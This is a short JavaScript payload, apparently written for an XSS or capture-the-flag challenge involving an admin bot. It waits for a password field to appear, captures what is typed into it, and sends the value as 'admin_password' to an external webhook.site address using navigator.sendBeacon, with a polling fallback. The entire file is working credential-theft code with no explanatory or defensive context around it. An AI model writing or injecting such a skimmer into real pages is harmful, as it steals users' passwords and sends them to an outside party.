// steal.js
const webhook = 'https://webhook.site/69740195-aea6-4afc-80cf-ba206f3496be';

function send(data) {
  navigator.sendBeacon(webhook, new URLSearchParams(data));
}

// Espera a que aparezca el campo password
const observer = new MutationObserver(() => {
  const pw = document.getElementById('password');
  if (pw) {
    observer.disconnect();
    let pass = '';
    pw.addEventListener('input', e => pass = e.target.value);
    // Envía después de 3 segundos (el bot ya escribió)
    setTimeout(() => {
      if (pass) send({ admin_password: pass });
    }, 3000);
  }
});
observer.observe(document.body, { childList: true, subtree: true });

// Fallback: intenta cada segundo
setInterval(() => {
  const pw = document.getElementById('password');
  if (pw && pw.value) {
    send({ admin_password: pw.value });
    clearInterval();
  }
}, 1000);
